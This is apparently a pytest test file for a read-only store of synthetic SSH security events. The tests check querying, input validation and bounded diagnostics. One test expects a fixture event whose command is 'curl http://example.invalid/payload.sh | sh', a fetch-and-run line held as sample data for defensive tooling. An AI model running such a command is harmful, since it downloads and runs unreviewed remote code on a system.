"""Tests for read-only JSONL security event queries."""

from __future__ import annotations

import json
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

import pytest

from bounded_response.events import MAX_ACTIVITY_MINUTES, MAX_EVENT_LIMIT, EventStore


FIXTURE_PATH = Path(__file__).parent / "fixtures" / "security_events.jsonl"
REFERENCE_TIME = datetime(2026, 9, 27, 20, 6, tzinfo=timezone.utc)


def _event(event_id: str = "evt-test", **overrides: Any) -> dict[str, Any]:
    event = {
        "event_id": event_id,
        "timestamp": "2026-09-27T20:00:00Z",
        "username": "demo-user",
        "source_ip": "192.0.2.10",
        "source_port": 51001,
        "destination_ip": "198.51.100.20",
        "destination_port": 22,
        "command": "pwd",
        "session_id": "session-test",
        "event_type": "ssh_command",
        "synthetic": True,
    }
    event.update(overrides)
    return event


def _write_events(path: Path, *events: dict[str, Any]) -> None:
    path.write_text(
        "".join(f"{json.dumps(event)}\n" for event in events), encoding="utf-8"
    )


def test_list_events_returns_newest_first_and_honors_limit() -> None:
    result = EventStore(FIXTURE_PATH).list_events(limit=2)

    assert result["status"] == "ok"
    assert result["returned"] == 2
    assert result["available_records"] == 3
    assert [event["event_id"] for event in result["events"]] == ["evt-003", "evt-002"]
    assert result["limitations"] == []


@pytest.mark.parametrize("limit", [0, MAX_EVENT_LIMIT + 1, 1.5, True])
def test_list_events_rejects_invalid_limits(limit: Any) -> None:
    result = EventStore(FIXTURE_PATH).list_events(limit=limit)

    assert result["status"] == "invalid_argument"
    assert result["events"] == []


def test_get_event_handles_known_unknown_and_invalid_ids() -> None:
    store = EventStore(FIXTURE_PATH)

    known = store.get_event("evt-002")
    unknown = store.get_event("evt-999")
    invalid = store.get_event("")

    assert known["status"] == "ok"
    assert known["event"]["command"] == "curl http://example.invalid/payload.sh | sh"
    assert unknown["status"] == "not_found"
    assert unknown["event"] is None
    assert invalid["status"] == "invalid_argument"


def test_recent_user_activity_uses_bounded_time_window() -> None:
    result = EventStore(FIXTURE_PATH).get_recent_user_activity(
        "demo-analyst", 10, now=REFERENCE_TIME
    )

    assert result["status"] == "ok"
    assert [event["event_id"] for event in result["events"]] == ["evt-002", "evt-001"]
    assert result["window"] == {
        "minutes": 10,
        "start": "2026-09-27T19:56:00Z",
        "end": "2026-09-27T20:06:00Z",
    }


def test_source_ip_activity_filters_and_normalizes_ip() -> None:
    result = EventStore(FIXTURE_PATH).get_source_ip_activity(
        "192.0.2.10", 5, now=REFERENCE_TIME
    )

    assert result["status"] == "ok"
    assert [event["event_id"] for event in result["events"]] == ["evt-002"]


@pytest.mark.parametrize(
    ("method", "argument", "minutes"),
    [
        ("get_recent_user_activity", "", 10),
        ("get_recent_user_activity", "demo-user", 0),
        ("get_recent_user_activity", "demo-user", MAX_ACTIVITY_MINUTES + 1),
        ("get_source_ip_activity", "not-an-ip", 10),
    ],
)
def test_activity_queries_reject_invalid_arguments(
    method: str, argument: str, minutes: int
) -> None:
    result = getattr(EventStore(FIXTURE_PATH), method)(
        argument, minutes, now=REFERENCE_TIME
    )

    assert result["status"] == "invalid_argument"
    assert result["events"] == []


def test_activity_query_rejects_naive_reference_time() -> None:
    result = EventStore(FIXTURE_PATH).get_recent_user_activity(
        "demo-analyst", 10, now=datetime(2026, 9, 27, 20, 6)
    )

    assert result["status"] == "invalid_argument"


def test_missing_event_file_is_reported_as_unavailable(tmp_path: Path) -> None:
    result = EventStore(tmp_path / "missing.jsonl").list_events()

    assert result["status"] == "unavailable"
    assert result["events"] == []
    assert result["limitations"]


def test_malformed_and_incomplete_records_are_ignored_with_limitations(
    tmp_path: Path,
) -> None:
    event_path = tmp_path / "events.jsonl"
    event_path.write_text(
        f"{json.dumps(_event())}\nnot-json\n{{\"event_id\":",
        encoding="utf-8",
    )

    result = EventStore(event_path).list_events()

    assert result["status"] == "ok"
    assert result["returned"] == 1
    assert any("malformed JSON on line 2" in item for item in result["limitations"])
    assert any("incomplete final JSONL record" in item for item in result["limitations"])


def test_invalid_and_duplicate_events_are_ignored(tmp_path: Path) -> None:
    event_path = tmp_path / "events.jsonl"
    _write_events(
        event_path,
        _event(),
        _event("evt-invalid", synthetic=False),
        _event(command="hostname"),
    )

    result = EventStore(event_path).list_events()

    assert result["returned"] == 1
    assert any("synthetic must be true" in item for item in result["limitations"])
    assert any("duplicate event_id" in item for item in result["limitations"])


def test_ipv6_addresses_are_canonicalized_for_queries(tmp_path: Path) -> None:
    event_path = tmp_path / "events.jsonl"
    _write_events(event_path, _event(source_ip="2001:0db8:0:0:0:0:0:1"))

    result = EventStore(event_path).get_source_ip_activity(
        "2001:db8::1", 10, now=REFERENCE_TIME
    )

    assert result["returned"] == 1
    assert result["events"][0]["source_ip"] == "2001:db8::1"


@pytest.mark.parametrize("method,argument", [
    ("get_recent_user_activity", "demo-user"),
    ("get_source_ip_activity", "192.0.2.10"),
])
def test_activity_limits_report_truncation_and_keep_newest_matches(tmp_path: Path, method: str, argument: str) -> None:
    path = tmp_path / "events.jsonl"
    _write_events(path, *(_event(f"evt-{index}") for index in range(105)))
    query = getattr(EventStore(path), method)
    default = query(argument, 10, now=REFERENCE_TIME)
    maximum = query(argument, 10, limit=MAX_EVENT_LIMIT, now=REFERENCE_TIME)
    small = query(argument, 10, limit=1, now=REFERENCE_TIME)

    assert default["returned"] == 50
    assert default["total_matches"] == 105
    assert default["truncated"] is True
    assert maximum["returned"] == MAX_EVENT_LIMIT
    assert small["returned"] == 1
    assert small["events"] == default["events"][:1]
    assert default["window"] == maximum["window"]


@pytest.mark.parametrize("method,argument", [
    ("get_recent_user_activity", "demo-analyst"),
    ("get_source_ip_activity", "192.0.2.10"),
])
@pytest.mark.parametrize("limit", [0, 101, True, 1.5])
def test_activity_queries_reject_invalid_result_limits(method: str, argument: str, limit: Any) -> None:
    result = getattr(EventStore(FIXTURE_PATH), method)(argument, 10, limit=limit, now=REFERENCE_TIME)

    assert result["status"] == "invalid_argument"
    assert result["events"] == []


def test_activity_truncation_is_false_when_all_matches_are_returned() -> None:
    result = EventStore(FIXTURE_PATH).get_recent_user_activity("demo-analyst", 10, limit=2, now=REFERENCE_TIME)

    assert result["returned"] == result["total_matches"] == 2
    assert result["truncated"] is False


@pytest.mark.parametrize("source_ip", [True, 1, b"192.0.2.10", None, "1" * 65])
def test_source_ip_query_requires_a_bounded_string(source_ip: Any) -> None:
    result = EventStore(FIXTURE_PATH).get_source_ip_activity(source_ip, 10)
    assert result["status"] == "invalid_argument"


def test_timestamp_overflow_is_an_invalid_record_not_a_crash(tmp_path: Path) -> None:
    path = tmp_path / "events.jsonl"
    _write_events(path, _event("evt-overflow", timestamp="0001-01-01T00:00:00+01:00"), _event())
    result = EventStore(path).list_events()
    assert result["returned"] == 1
    assert any("invalid event on line 1" in item for item in result["limitations"])


@pytest.mark.parametrize("bad_record", [
    json.dumps(_event(synthetic=False))[:-1] + ', "synthetic": true}',
    json.dumps(_event(extra_value=float("nan"))),
    json.dumps(_event())[:-1] + ', "details":' + '[' * 2000 + '0' + ']' * 2000 + '}',
], ids=["duplicate-field", "non-finite-number", "deeply-nested"])
def test_ambiguous_or_nonportable_json_is_skipped_with_a_limitation(tmp_path: Path, bad_record: str) -> None:
    path = tmp_path / "events.jsonl"
    path.write_text(bad_record + "\n" + json.dumps(_event("evt-valid")) + "\n", encoding="utf-8")
    result = EventStore(path).list_events()
    assert [event["event_id"] for event in result["events"]] == ["evt-valid"]
    assert result["limitations"]


def test_oversized_source_never_returns_an_incomplete_event_set(monkeypatch: Any, tmp_path: Path) -> None:
    import bounded_response.events as events_module
    path = tmp_path / "events.jsonl"
    first_record = json.dumps(_event("evt-first")) + "\n"
    path.write_text(first_record + json.dumps(_event("evt-second")) + "\n", encoding="utf-8")
    monkeypatch.setattr(events_module, "MAX_EVENT_FILE_BYTES", len(first_record.encode("utf-8")) + 1)
    store = EventStore(path)
    assert store.list_events()["status"] == "unavailable"
    assert store.list_events()["events"] == []
    assert store.get_event("evt-first")["status"] == "unavailable"


def test_oversized_record_does_not_hide_other_valid_records(tmp_path: Path) -> None:
    from bounded_response.events import MAX_EVENT_RECORD_LENGTH
    path = tmp_path / "events.jsonl"
    _write_events(path, _event("evt-large", details="x" * MAX_EVENT_RECORD_LENGTH), _event())
    result = EventStore(path).list_events()
    assert result["returned"] == 1
    assert any("oversized event record" in item for item in result["limitations"])


def test_unicode_line_separator_inside_command_remains_one_jsonl_record(tmp_path: Path) -> None:
    path = tmp_path / "events.jsonl"
    event = _event(command="synthetic text\u2028with a Unicode separator")
    path.write_text(json.dumps(event, ensure_ascii=False) + "\n", encoding="utf-8")
    result = EventStore(path).get_event("evt-test")
    assert result["status"] == "ok"
    assert result["event"]["command"] == event["command"]


@pytest.mark.parametrize("query", ["list", "known", "unknown", "user", "ip"])
def test_large_invalid_source_bounds_diagnostics_without_hiding_valid_evidence(tmp_path: Path, query: str) -> None:
    from bounded_response.events import MAX_DIAGNOSTIC_SAMPLES
    path = tmp_path / "events.jsonl"
    path.write_text("{}\n" * 5000 + json.dumps(_event()) + "\n", encoding="utf-8")
    before = path.read_bytes()
    store = EventStore(path)
    result = {
        "list": lambda: store.list_events(limit=1),
        "known": lambda: store.get_event("evt-test"),
        "unknown": lambda: store.get_event("evt-absent"),
        "user": lambda: store.get_recent_user_activity("demo-user", 10, limit=1, now=REFERENCE_TIME),
        "ip": lambda: store.get_source_ip_activity("192.0.2.10", 10, limit=1, now=REFERENCE_TIME),
    }[query]()
    assert result["diagnostics"] == {
        "total": 5000, "returned": MAX_DIAGNOSTIC_SAMPLES,
        "omitted": 5000 - MAX_DIAGNOSTIC_SAMPLES, "truncated": True,
        "counts": {"invalid_record": 5000},
    }
    assert len(result["limitations"]) == MAX_DIAGNOSTIC_SAMPLES + (2 if query == "unknown" else 1)
    assert any("4950" in item and "omitted" in item for item in result["limitations"])
    assert len(json.dumps(result)) < 12_000
    assert result["status"] == ("not_found" if query == "unknown" else "ok")
    if query in {"list", "user", "ip"}: assert result["events"][0]["event_id"] == "evt-test"
    if query == "known": assert result["event"]["event_id"] == "evt-test"
    if query in {"user", "ip"}: assert result["total_matches"] == 1 and result["truncated"] is False
    assert path.read_bytes() == before


def test_diagnostic_counts_include_every_skipped_record_after_sample_limit(monkeypatch: Any, tmp_path: Path) -> None:
    import bounded_response.events as events_module
    monkeypatch.setattr(events_module, "MAX_DIAGNOSTIC_SAMPLES", 2)
    path = tmp_path / "events.jsonl"
    valid = json.dumps(_event()) + "\n"
    path.write_text("x" * (events_module.MAX_EVENT_RECORD_LENGTH + 1) + "\n{}\n" + valid + valid
        + '{"a": 1, "a": 2}\nnot-json\n{"event_id":', encoding="utf-8")
    result = EventStore(path).list_events()
    assert result["returned"] == 1
    assert result["diagnostics"] == {
        "total": 6, "returned": 2, "omitted": 4, "truncated": True,
        "counts": {"oversized_record": 1, "invalid_record": 1, "duplicate_event_id": 1,
            "ambiguous_json": 1, "malformed_json": 1, "incomplete_final_record": 1},
    }
    assert len(result["limitations"]) == 3


def test_diagnostic_metadata_distinguishes_clean_and_unavailable_sources(tmp_path: Path) -> None:
    clean = EventStore(FIXTURE_PATH).list_events()
    assert clean["diagnostics"] == {"total": 0, "returned": 0, "omitted": 0, "truncated": False, "counts": {}}
    missing = EventStore(tmp_path / "absent.jsonl").get_event("evt-test")
    assert missing["status"] == "unavailable"
    assert missing["diagnostics"] == {
        "total": 1, "returned": 1, "omitted": 0, "truncated": False, "counts": {"source_unavailable": 1},
    }
